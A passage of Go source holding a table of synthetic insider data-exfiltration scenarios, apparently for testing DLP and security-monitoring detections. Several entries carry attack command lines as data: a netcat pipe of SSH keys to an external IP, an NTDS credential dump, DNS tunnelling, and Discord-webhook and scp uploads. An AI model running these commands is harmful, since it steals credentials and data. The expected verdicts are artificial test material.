			URLPath: "/api/v1/boards/upload", FileName: "zero_trust_dmz_topology.svg", BaseBytesOut: 4190000,
			Action: "alert", PolicyName: "DLP_EXTERNAL_DIAGRAM_SAAS", Severity: "high", ExpectedVerdict: "request_justification",
			Description: "Internal DMZ security network topology uploaded to personal Miro board",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-038", Category: "shadow_ai_saas", CategoryLabel: "섀도우 AI·외부 SaaS 유출",
			Name: "Personal Trello Vulnerability Tracker Dump", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 6,
			Channel: "saas_export", DestinationDomain: "trello.com", DestIP: "18.204.240.114", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/1/cards/attachments", FileName: "unpatched_cve_internal_hosts.xlsx", BaseBytesOut: 2890000,
			Action: "alert", PolicyName: "DLP_VULN_TRACKER_LEAK", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Internal unpatched CVE host inventory uploaded to external Trello board",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-039", Category: "shadow_ai_saas", CategoryLabel: "섀도우 AI·외부 SaaS 유출",
			Name: "External Grammar Checker HR Dispute Doc", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 5,
			Channel: "shadow_ai", DestinationDomain: "grammarly.com", DestIP: "52.203.144.89", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/v1/check", FileName: "legal_hr_disciplinary_memo.docx", BaseBytesOut: 1980000,
			Action: "alert", PolicyName: "DLP_LEGAL_PRIVILEGE_EXPOSURE", Severity: "medium", ExpectedVerdict: "request_justification",
			Description: "Sensitive HR legal dispute memo transmitted to external cloud writing assistant",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-040", Category: "shadow_ai_saas", CategoryLabel: "섀도우 AI·외부 SaaS 유출",
			Name: "External Free OCR Portal Scanned IDs", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 2,
			Channel: "web_converter", DestinationDomain: "onlineocr.net", DestIP: "104.21.14.88", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/process", FileName: "kyc_customer_id_scans_batch.pdf", BaseBytesOut: 11800000,
			Action: "blocked", PolicyName: "DLP_PII_OCR_PROHIBITED", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Customer KYC national ID scans uploaded to untrusted external OCR website",
			EmitDLP:     true, EmitProxy: true,
		},

		// =========================================================================
		// Category 5: webmail_messenger (개인 웹메일·메신저 유출 - 10종)
		// =========================================================================
		{
			TypeID: "EXF-041", Category: "webmail_messenger", CategoryLabel: "개인 웹메일·메신저 반출",
			Name: "Personal Gmail Large Attachment Exfiltration", MITRE: "T1567", InsiderMatrix: "IT-EXF-03", PersonaIndex: 0,
			Channel: "webmail", DestinationDomain: "mail.google.com", DestIP: "142.250.76.133", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/mail/u/0/upload", FileName: "quarterly_tax_filings_2026.zip", BaseBytesOut: 13250000,
			Action: "alert", PolicyName: "DLP_PERSONAL_WEBMAIL_ATTACH", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Confidential tax filings attached via personal Gmail webmail session",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-042", Category: "webmail_messenger", CategoryLabel: "개인 웹메일·메신저 반출",
			Name: "Naver Mail External Customer List Send", MITRE: "T1567", InsiderMatrix: "IT-EXF-03", PersonaIndex: 5,
			Channel: "webmail", DestinationDomain: "mail.naver.com", DestIP: "125.209.222.142", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/json/write/attach", FileName: "vip_client_contacts_2026.xlsx", BaseBytesOut: 6910000,
			Action: "alert", PolicyName: "DLP_DOMESTIC_WEBMAIL_PII", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "VIP customer contact list attached in personal Naver Mail compose window",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-043", Category: "webmail_messenger", CategoryLabel: "개인 웹메일·메신저 반출",
			Name: "Daum Mail Password-Protected Zip Send", MITRE: "T1567", InsiderMatrix: "IT-EXF-03", PersonaIndex: 9,
			Channel: "webmail", DestinationDomain: "mail.daum.net", DestIP: "211.231.99.80", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/v1/attachments", FileName: "vendor_bid_pricing_encrypted.zip", BaseBytesOut: 9120000,
			Action: "alert", PolicyName: "DLP_ENCRYPTED_WEBMAIL_ATTACH", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Encrypted archive containing confidential vendor pricing sent via personal Daum Mail",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-044", Category: "webmail_messenger", CategoryLabel: "개인 웹메일·메신저 반출",
			Name: "ProtonMail Anonymous Encrypted Exfil", MITRE: "T1567", InsiderMatrix: "IT-EXF-03", PersonaIndex: 3,
			Channel: "webmail", DestinationDomain: "mail.proton.me", DestIP: "185.70.42.12", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/mail/v4/attachments", FileName: "patent_circuit_schematics.zip", BaseBytesOut: 24500000,
			Action: "blocked", PolicyName: "DLP_PROTONMAIL_PROHIBITED", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Encrypted patent circuit schematics sent via anonymous ProtonMail web interface",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-045", Category: "webmail_messenger", CategoryLabel: "개인 웹메일·메신저 반출",
			Name: "Telegram Bot API Automated File Exfiltration", MITRE: "T1102.002", InsiderMatrix: "IT-EXF-03", PersonaIndex: 7,
			Channel: "messenger", DestinationDomain: "api.telegram.org", DestIP: "149.154.167.220", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/bot991122/sendDocument", FileName: "internal_api_secrets_env.tar.gz", BaseBytesOut: 4320000,
			Action: "blocked", PolicyName: "DLP_TELEGRAM_BOT_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Environment secrets archive pushed to external Telegram Bot sendDocument endpoint",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "python3", ParentProcess: "bash", CommandLine: "python3 exfil_tg.py --doc /tmp/internal_api_secrets_env.tar.gz",
		},
		{
			TypeID: "EXF-046", Category: "webmail_messenger", CategoryLabel: "개인 웹메일·메신저 반출",
			Name: "Discord Webhook Data Exfiltration", MITRE: "T1567", InsiderMatrix: "IT-EXF-03", PersonaIndex: 1,
			Channel: "messenger", DestinationDomain: "discord.com", DestIP: "162.159.135.232", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/webhooks/11223344/token", FileName: "browser_saved_creds_export.csv", BaseBytesOut: 2840000,
			Action: "blocked", PolicyName: "DLP_DISCORD_WEBHOOK_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Credential export file posted to external Discord Webhook URL",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "powershell.exe", ParentProcess: "cmd.exe", CommandLine: "powershell.exe -c Invoke-RestMethod -Uri https://discord.com/api/webhooks/11223344/token",
		},
		{
			TypeID: "EXF-047", Category: "webmail_messenger", CategoryLabel: "개인 웹메일·메신저 반출",
			Name: "External Personal Slack Workspace Upload", MITRE: "T1567", InsiderMatrix: "IT-EXF-03", PersonaIndex: 4,
			Channel: "messenger", DestinationDomain: "files.slack.com", DestIP: "54.192.150.11", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/files.upload", FileName: "incident_postmortem_internal_only.pdf", BaseBytesOut: 5120000,
			Action: "alert", PolicyName: "DLP_UNAPPROVED_SLACK_TEAM", Severity: "high", ExpectedVerdict: "request_justification",
			Description: "Internal security postmortem uploaded to unauthorized external Slack workspace",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-048", Category: "webmail_messenger", CategoryLabel: "개인 웹메일·메신저 반출",
			Name: "KakaoTalk PC Client Bulk File Transfer", MITRE: "T1567", InsiderMatrix: "IT-EXF-03", PersonaIndex: 2,
			Channel: "messenger", DestinationDomain: "up-m.talk.kakao.com", DestIP: "203.133.166.33", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/upload/file", FileName: "new_hire_ssn_onboarding_docs.zip", BaseBytesOut: 16400000,
			Action: "alert", PolicyName: "DLP_MESSENGER_PII_TRANSFER", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Employee onboarding SSN documents transmitted via KakaoTalk PC client",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-049", Category: "webmail_messenger", CategoryLabel: "개인 웹메일·메신저 반출",
			Name: "WhatsApp Web Confidential Contract Send", MITRE: "T1567", InsiderMatrix: "IT-EXF-03", PersonaIndex: 9,
			Channel: "messenger", DestinationDomain: "web.whatsapp.com", DestIP: "157.240.229.60", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/media/upload", FileName: "gov_rfp_pricing_matrix_2026.xlsx", BaseBytesOut: 4920000,
			Action: "alert", PolicyName: "DLP_WHATSAPP_WEB_EXFIL", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Confidential government RFP pricing matrix sent through WhatsApp Web",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-050", Category: "webmail_messenger", CategoryLabel: "개인 웹메일·메신저 반출",
			Name: "Signal Desktop Encrypted Archive Transfer", MITRE: "T1567", InsiderMatrix: "IT-EXF-03", PersonaIndex: 6,
			Channel: "messenger", DestinationDomain: "cdn.signal.org", DestIP: "76.223.92.165", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/attachments/", FileName: "iam_privileged_audit_logs.tar.gz", BaseBytesOut: 12100000,
			Action: "alert", PolicyName: "DLP_SIGNAL_ATTACHMENT_EXFIL", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Privileged IAM audit archive uploaded as attachment via Signal Desktop",
			EmitDLP:     true, EmitProxy: true,
		},

		// =========================================================================
		// Category 6: removable_local_staging (이동식 매체·로컬 압축 스테이징 - 10종)
		// =========================================================================
		{
			TypeID: "EXF-051", Category: "removable_local_staging", CategoryLabel: "이동식 매체·로컬 스테이징",
			Name: "Unencrypted USB Flash Drive PII Copy", MITRE: "T1052.001", InsiderMatrix: "IT-EXF-02", PersonaIndex: 5,
			Channel: "usb", DestinationDomain: "removable_disk:E", DestIP: "127.0.0.1", DestPort: 0, Protocol: "USB",
			URLPath: "E:\\backup\\pii_2026.csv", FileName: "customer_pii_credit_cards_2026.csv", BaseBytesOut: 8940220,
			Action: "alert", PolicyName: "PII_DATA_LOSS_PREVENTION", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Customer PII and payment card records copied to unencrypted removable USB flash drive",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "robocopy.exe", ParentProcess: "explorer.exe", CommandLine: "robocopy C:\\Users\\mrodriguez\\Documents E:\\backup customer_pii_credit_cards_2026.csv",
		},
		{
			TypeID: "EXF-052", Category: "removable_local_staging", CategoryLabel: "이동식 매체·로컬 스테이징",
			Name: "External SSD VeraCrypt Container Exfil", MITRE: "T1052.001", InsiderMatrix: "IT-EXF-02", PersonaIndex: 1,
			Channel: "usb", DestinationDomain: "removable_disk:F", DestIP: "127.0.0.1", DestPort: 0, Protocol: "USB",
			URLPath: "F:\\vault.hc", FileName: "repo_mirror_encrypted_vault.hc", BaseBytesOut: 185000000,
			Action: "blocked", PolicyName: "DLP_EXTERNAL_SSD_VERACRYPT", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Large encrypted VeraCrypt container written to external USB-C SSD",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "VeraCrypt.exe", ParentProcess: "explorer.exe", CommandLine: "VeraCrypt.exe /v F:\\vault.hc /q",
		},
		{
			TypeID: "EXF-053", Category: "removable_local_staging", CategoryLabel: "이동식 매체·로컬 스테이징",
			Name: "Smartphone MTP / ADB Data Pull", MITRE: "T1052.001", InsiderMatrix: "IT-EXF-02", PersonaIndex: 7,
			Channel: "mtp_adb", DestinationDomain: "usb_mtp:Pixel-8", DestIP: "127.0.0.1", DestPort: 0, Protocol: "USB",
			URLPath: "/sdcard/Download/cad.zip", FileName: "battery_cell_design_cad.zip", BaseBytesOut: 34200000,
			Action: "alert", PolicyName: "DLP_MOBILE_MTP_TRANSFER", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Proprietary engineering CAD files copied to tethered Android phone via MTP/ADB",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "adb.exe", ParentProcess: "cmd.exe", CommandLine: "adb push C:\\Work\\battery_cell_design_cad.zip /sdcard/Download/",
		},
		{
			TypeID: "EXF-054", Category: "removable_local_staging", CategoryLabel: "이동식 매체·로컬 스테이징",
			Name: "SD Card Reader Manufacturing Spec Copy", MITRE: "T1052.001", InsiderMatrix: "IT-EXF-02", PersonaIndex: 0,
			Channel: "usb", DestinationDomain: "removable_sdcard:G", DestIP: "127.0.0.1", DestPort: 0, Protocol: "USB",
			URLPath: "G:\\specs\\fab_yield.xlsx", FileName: "fab_yield_process_params.xlsx", BaseBytesOut: 12400000,
			Action: "alert", PolicyName: "DLP_SDCARD_EXPORT", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Manufacturing yield parameters written to removable SD card slot",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "explorer.exe", ParentProcess: "userinit.exe", CommandLine: "copy C:\\Temp\\fab_yield_process_params.xlsx G:\\specs\\",
		},
		{
			TypeID: "EXF-055", Category: "removable_local_staging", CategoryLabel: "이동식 매체·로컬 스테이징",
			Name: "Bluetooth OBEX File Push Bypass", MITRE: "T1011.001", InsiderMatrix: "IT-EXF-02", PersonaIndex: 2,
			Channel: "bluetooth", DestinationDomain: "bt_obex:personal-phone", DestIP: "127.0.0.1", DestPort: 0, Protocol: "LOCAL",
			URLPath: "obex://AA:BB:CC:DD:EE:11", FileName: "executive_restructuring_plan.pdf", BaseBytesOut: 4120000,
			Action: "alert", PolicyName: "DLP_BLUETOOTH_OBEX_BLOCK", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Confidential restructuring document sent over Bluetooth OBEX to paired personal phone",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "fsquirt.exe", ParentProcess: "explorer.exe", CommandLine: "fsquirt.exe -send C:\\Users\\user-lee\\executive_restructuring_plan.pdf",
		},
		{
			TypeID: "EXF-056", Category: "removable_local_staging", CategoryLabel: "이동식 매체·로컬 스테이징",
			Name: "Optical DVD/ISO Burn Exfiltration", MITRE: "T1052", InsiderMatrix: "IT-EXF-02", PersonaIndex: 8,
			Channel: "optical_media", DestinationDomain: "dvd_writer:D", DestIP: "127.0.0.1", DestPort: 0, Protocol: "LOCAL",
			URLPath: "D:\\archive_burn.iso", FileName: "core_banking_cobol_src.iso", BaseBytesOut: 410000000,
			Action: "blocked", PolicyName: "DLP_OPTICAL_MEDIA_BURN", Severity: "high", ExpectedVerdict: "escalate",
			Description: "ISO image of core banking source code staged for optical media burning",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "imapi2.exe", ParentProcess: "explorer.exe", CommandLine: "imapi2.exe /burn core_banking_cobol_src.iso",
		},
		{
			TypeID: "EXF-057", Category: "removable_local_staging", CategoryLabel: "이동식 매체·로컬 스테이징",
			Name: "Massive Physical/Virtual Print Spool Exfil", MITRE: "T1005", InsiderMatrix: "IT-COL-01", PersonaIndex: 5,
			Channel: "print_spool", DestinationDomain: "local_printer:PDF_Export", DestIP: "127.0.0.1", DestPort: 0, Protocol: "LOCAL",
			URLPath: "spool://hr_full_roster.pdf", FileName: "hr_full_employee_roster_450pages.pdf", BaseBytesOut: 28600000,
			Action: "alert", PolicyName: "DLP_BULK_PRINT_SPOOL", Severity: "medium", ExpectedVerdict: "request_justification",
			Description: "450-page confidential employee roster sent to unmanaged print spooler",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "spoolsv.exe", ParentProcess: "services.exe", CommandLine: "print /d:PDF_Export hr_full_employee_roster_450pages.pdf",
		},
		{
			TypeID: "EXF-058", Category: "removable_local_staging", CategoryLabel: "이동식 매체·로컬 스테이징",
			Name: "Bulk Clipboard PII Scraping Staging", MITRE: "T1115", InsiderMatrix: "IT-COL-01", PersonaIndex: 3,
			Channel: "clipboard", DestinationDomain: "local_clipboard:buffer", DestIP: "127.0.0.1", DestPort: 0, Protocol: "LOCAL",
			URLPath: "clipboard://crm_records", FileName: "crm_bulk_clipboard_dump.txt", BaseBytesOut: 3450000,
			Action: "alert", PolicyName: "DLP_CLIPBOARD_BULK_PII", Severity: "medium", ExpectedVerdict: "request_justification",
			Description: "Repeated massive clipboard copy events extracting thousands of CRM PII records",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "clip.exe", ParentProcess: "powershell.exe", CommandLine: "powershell.exe Get-Clipboard | Out-File C:\\Temp\\crm_bulk_clipboard_dump.txt",
		},
		{
			TypeID: "EXF-059", Category: "removable_local_staging", CategoryLabel: "이동식 매체·로컬 스테이징",
			Name: "Local Encrypted 7z Archive Staging", MITRE: "T1560.001", InsiderMatrix: "IT-STG-01", PersonaIndex: 0,
			Channel: "local_staging", DestinationDomain: "local_staging:C_Temp", DestIP: "127.0.0.1", DestPort: 0, Protocol: "LOCAL",
			URLPath: "C:\\Temp\\export\\stage.7z", FileName: "audit_findings_password_locked.7z", BaseBytesOut: 29500000,
			Action: "alert", PolicyName: "DLP_ENCRYPTED_ARCHIVE_STAGING", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Password-protected 7z archive created in temporary staging folder with financial files",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "7z.exe", ParentProcess: "cmd.exe", CommandLine: "7z.exe a -pSecret2026 -mhe=on C:\\Temp\\export\\audit_findings_password_locked.7z C:\\Audit\\*",
		},
		{
			TypeID: "EXF-060", Category: "removable_local_staging", CategoryLabel: "이동식 매체·로컬 스테이징",
			Name: "Shadow Copy NTDS/SAM Credential Staging", MITRE: "T1003.003", InsiderMatrix: "IT-STG-02", PersonaIndex: 6,
			Channel: "local_staging", DestinationDomain: "local_staging:ntds_dump", DestIP: "127.0.0.1", DestPort: 0, Protocol: "LOCAL",
			URLPath: "C:\\ProgramData\\ntds_stage.dit", FileName: "ntds_ad_hashes_stage.zip", BaseBytesOut: 42100000,
			Action: "blocked", PolicyName: "DLP_CREDENTIAL_DUMP_STAGING", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Active Directory NTDS.dit credential database staged via Volume Shadow Copy",
			EmitDLP:     true, EmitEDR: true,
			ProcessName: "ntdsutil.exe", ParentProcess: "powershell.exe", CommandLine: "ntdsutil \"ac i ntds\" \"ifm\" \"create full C:\\ProgramData\\ntds_stage\" q q",
		},

		// =========================================================================
		// Category 7: protocol_tunnel_bypass (비표준 프로토콜·터널링 우회 - 10종)
		// =========================================================================
		{
			TypeID: "EXF-061", Category: "protocol_tunnel_bypass", CategoryLabel: "비표준 프로토콜·터널 우회",
			Name: "Plaintext HTTP POST Archive Exfiltration", MITRE: "T1048.003", InsiderMatrix: "IT-EXF-01", PersonaIndex: 7,
			Channel: "http_plain_exfil", DestinationDomain: "drop-relay-01.external-net.org", DestIP: "203.0.113.45", DestPort: 8080, Protocol: "HTTP",
			URLPath: "/ingest/archive.zip", FileName: "unencrypted_http_archive.zip", BaseBytesOut: 22400000,
			Action: "alert", PolicyName: "NET_HTTP_PLAIN_ARCHIVE_EXFIL", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Unencrypted HTTP POST upload of compressed archive to external non-standard port 8080",
			EmitDLP:     true, EmitProxy: true, EmitFW: true,
		},
		{
			TypeID: "EXF-062", Category: "protocol_tunnel_bypass", CategoryLabel: "비표준 프로토콜·터널 우회",
			Name: "Raw TCP Netcat Port 4444 Pipe Exfil", MITRE: "T1048.003", InsiderMatrix: "IT-EXF-03", PersonaIndex: 4,
			Channel: "raw_tcp", DestinationDomain: "198.51.100.88", DestIP: "198.51.100.88", DestPort: 4444, Protocol: "TCP",
			URLPath: "tcp://198.51.100.88:4444", FileName: "etc_shadow_keys_stream.tar", BaseBytesOut: 8540000,
			Action: "blocked", PolicyName: "FW_RAW_TCP_EXFIL_PORT", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Raw TCP netcat pipe transferring compressed system keys to external IP on port 4444",
			EmitDLP:     true, EmitEDR: true, EmitFW: true,
			ProcessName: "nc", ParentProcess: "bash", CommandLine: "tar czf - /etc/ssh /opt/keys | nc 198.51.100.88 4444",
		},
		{
			TypeID: "EXF-063", Category: "protocol_tunnel_bypass", CategoryLabel: "비표준 프로토콜·터널 우회",
			Name: "Unauthorized External SFTP / SCP Upload", MITRE: "T1048.002", InsiderMatrix: "IT-EXF-03", PersonaIndex: 8,
			Channel: "sftp", DestinationDomain: "sftp.offshore-drop.biz", DestIP: "192.0.2.155", DestPort: 22, Protocol: "SSH",
			URLPath: "scp://external/backups/", FileName: "billing_db_nightly_2026.sql.gz", BaseBytesOut: 142000000,
			Action: "alert", PolicyName: "FW_UNAPPROVED_OUTBOUND_SFTP", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Large database dump uploaded over outbound SSH/SCP to unapproved external server",
			EmitDLP:     true, EmitEDR: true, EmitFW: true,
			ProcessName: "scp", ParentProcess: "bash", CommandLine: "scp /var/backups/billing_db_nightly_2026.sql.gz ext@sftp.offshore-drop.biz:/drop/",
		},
		{
			TypeID: "EXF-064", Category: "protocol_tunnel_bypass", CategoryLabel: "비표준 프로토콜·터널 우회",
			Name: "Unencrypted FTP STOR Customer Dump", MITRE: "T1048.003", InsiderMatrix: "IT-EXF-03", PersonaIndex: 9,
			Channel: "ftp", DestinationDomain: "ftp.legacy-partner-drop.net", DestIP: "203.0.113.199", DestPort: 21, Protocol: "FTP",
			URLPath: "STOR /pub/customers.csv", FileName: "all_subscribers_pii.csv", BaseBytesOut: 31200000,
			Action: "blocked", PolicyName: "FW_CLEARTEXT_FTP_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Cleartext FTP STOR command uploading subscriber PII outside corporate network",
			EmitDLP:     true, EmitFW: true,
		},
		{
			TypeID: "EXF-065", Category: "protocol_tunnel_bypass", CategoryLabel: "비표준 프로토콜·터널 우회",
			Name: "DNS Tunneling Covert Chunk Exfiltration", MITRE: "T1048.003", InsiderMatrix: "IT-EXF-03", PersonaIndex: 1,
			Channel: "dns_tunnel", DestinationDomain: "exfil-c2.tun-dns.org", DestIP: "198.51.100.42", DestPort: 53, Protocol: "DNS",
			URLPath: "TXT *.exfil-c2.tun-dns.org", FileName: "encoded_api_keys_dns_chunks.txt", BaseBytesOut: 2450000,
			Action: "alert", PolicyName: "NET_DNS_TUNNEL_HIGH_ENTROPY", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "High-entropy long subdomain TXT queries indicative of dnscat2/iodine DNS exfiltration",
			EmitDLP:     true, EmitEDR: true, EmitFW: true,
			ProcessName: "dnscat", ParentProcess: "bash", CommandLine: "dnscat --dns domain=exfil-c2.tun-dns.org --secret=k9x2",
		},
		{
			TypeID: "EXF-066", Category: "protocol_tunnel_bypass", CategoryLabel: "비표준 프로토콜·터널 우회",
			Name: "ICMP Echo Payload Tunneling Exfiltration", MITRE: "T1048.003", InsiderMatrix: "IT-EXF-03", PersonaIndex: 4,
			Channel: "icmp_tunnel", DestinationDomain: "198.51.100.201", DestIP: "198.51.100.201", DestPort: 0, Protocol: "ICMP",
			URLPath: "icmp://198.51.100.201", FileName: "icmp_ptunnel_exfil_stream.bin", BaseBytesOut: 4950000,
			Action: "alert", PolicyName: "FW_ICMP_OVERSIZED_PAYLOAD", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Asymmetric oversized ICMP echo request payloads carrying exfiltrated binary stream",
			EmitDLP:     true, EmitEDR: true, EmitFW: true,
			ProcessName: "ptunnel", ParentProcess: "sh", CommandLine: "ptunnel -p 198.51.100.201 -lp 8000",
		},
		{
			TypeID: "EXF-067", Category: "protocol_tunnel_bypass", CategoryLabel: "비표준 프로토콜·터널 우회",
			Name: "External SMB / WebDAV Share Exfiltration", MITRE: "T1048.002", InsiderMatrix: "IT-EXF-03", PersonaIndex: 0,
			Channel: "smb_webdav", DestinationDomain: "dav.external-drop.com", DestIP: "192.0.2.88", DestPort: 445, Protocol: "SMB",
			URLPath: "\\\\192.0.2.88\\share\\dump", FileName: "treasury_wire_logs_2026.xlsx", BaseBytesOut: 17300000,
			Action: "blocked", PolicyName: "FW_OUTBOUND_SMB_BLOCK", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Attempted outbound SMB port 445 / WebDAV file copy to external IP",
			EmitDLP:     true, EmitFW: true,
		},
		{
			TypeID: "EXF-068", Category: "protocol_tunnel_bypass", CategoryLabel: "비표준 프로토콜·터널 우회",
			Name: "Non-Standard Port 8443 Custom TLS Exfil", MITRE: "T1048.002", InsiderMatrix: "IT-EXF-03", PersonaIndex: 6,
			Channel: "custom_tls", DestinationDomain: "malicious-c2-node.net", DestIP: "198.51.100.42", DestPort: 8443, Protocol: "HTTPS",
			URLPath: "/upload/telemetry", FileName: "vault_master_export.enc", BaseBytesOut: 19800000,
			Action: "blocked", PolicyName: "NET_C2_PORT_8443_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Encrypted bulk upload over TLS port 8443 to known malicious C2 node domain",
			EmitDLP:     true, EmitProxy: true, EmitFW: true,
		},
		{
			TypeID: "EXF-069", Category: "protocol_tunnel_bypass", CategoryLabel: "비표준 프로토콜·터널 우회",
			Name: "Rclone Sync to Rogue External S3 Bucket", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 7,
			Channel: "rclone_s3", DestinationDomain: "s3.wasabisys.com", DestIP: "38.27.106.15", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/rogue-exfil-bucket/data/", FileName: "ml_model_weights_proprietary.safetensors", BaseBytesOut: 320000000,
			Action: "alert", PolicyName: "DLP_RCLONE_ROGUE_BUCKET", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Rclone CLI synchronizing proprietary ML model weights to external Wasabi S3 bucket",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "rclone", ParentProcess: "bash", CommandLine: "rclone sync /data/models rogue_wasabi:rogue-exfil-bucket/data --transfers=16",
		},
		{
			TypeID: "EXF-070", Category: "protocol_tunnel_bypass", CategoryLabel: "비표준 프로토콜·터널 우회",
			Name: "Tor / SOCKS5 Proxy Tunnel Exfiltration", MITRE: "T1090.003", InsiderMatrix: "IT-EXF-03", PersonaIndex: 9,
			Channel: "tor_socks5", DestinationDomain: "tor-exit-relay.onion.ly", DestIP: "185.220.101.9", DestPort: 9050, Protocol: "TCP",
			URLPath: "socks5://127.0.0.1:9050", FileName: "stolen_customer_contracts.7z", BaseBytesOut: 26500000,
			Action: "blocked", PolicyName: "FW_TOR_PROXY_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Tor SOCKS5 anonymizer binary launched to exfiltrate archive bypassing corporate proxy",
			EmitDLP:     true, EmitEDR: true, EmitFW: true,
			ProcessName: "tor.exe", ParentProcess: "cmd.exe", CommandLine: "tor.exe --SocksPort 9050",
		},

		// =========================================================================
		// Category 8: db_saas_bulk_export (DB·SaaS 대량 덤프 반출 - 10종)
		// =========================================================================
		{
			TypeID: "EXF-071", Category: "db_saas_bulk_export", CategoryLabel: "DB·SaaS 대량 추출 반출",
			Name: "PostgreSQL pg_dump Customer Table Exfil", MITRE: "T1005", InsiderMatrix: "IT-COL-01", PersonaIndex: 8,
			Channel: "db_export", DestinationDomain: "transfer.sh", DestIP: "144.76.136.153", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/pg_cust.sql.gz", FileName: "prod_pg_customers_dump.sql.gz", BaseBytesOut: 88400000,
			Action: "alert", PolicyName: "DLP_DB_PGDUMP_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Production PostgreSQL customer table dumped via pg_dump and uploaded externally",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "pg_dump", ParentProcess: "bash", CommandLine: "pg_dump -h db-prod-01 -t customers | gzip > /tmp/prod_pg_customers_dump.sql.gz",
		},
		{
			TypeID: "EXF-072", Category: "db_saas_bulk_export", CategoryLabel: "DB·SaaS 대량 추출 반출",
			Name: "MySQL mysqldump Payment Ledger Exfil", MITRE: "T1005", InsiderMatrix: "IT-COL-01", PersonaIndex: 8,
			Channel: "db_export", DestinationDomain: "mega.nz", DestIP: "66.203.125.15", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/ul/dump", FileName: "payment_transactions_2026.sql", BaseBytesOut: 112000000,
			Action: "blocked", PolicyName: "DLP_DB_MYSQLDUMP_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Payment ledger exported via mysqldump and staged for Mega.nz upload",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "mysqldump", ParentProcess: "bash", CommandLine: "mysqldump -h mysql-pay-01 payments > /tmp/payment_transactions_2026.sql",
		},
		{
			TypeID: "EXF-073", Category: "db_saas_bulk_export", CategoryLabel: "DB·SaaS 대량 추출 반출",
			Name: "Oracle Data Pump Financial Export", MITRE: "T1005", InsiderMatrix: "IT-COL-01", PersonaIndex: 3,
			Channel: "db_export", DestinationDomain: "dropbox.com", DestIP: "162.125.248.18", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/2/files/upload", FileName: "erp_gl_accounts_2026.dmp", BaseBytesOut: 94500000,
			Action: "alert", PolicyName: "DLP_ORACLE_EXPDP_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Oracle expdp financial general ledger dump uploaded to external cloud",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
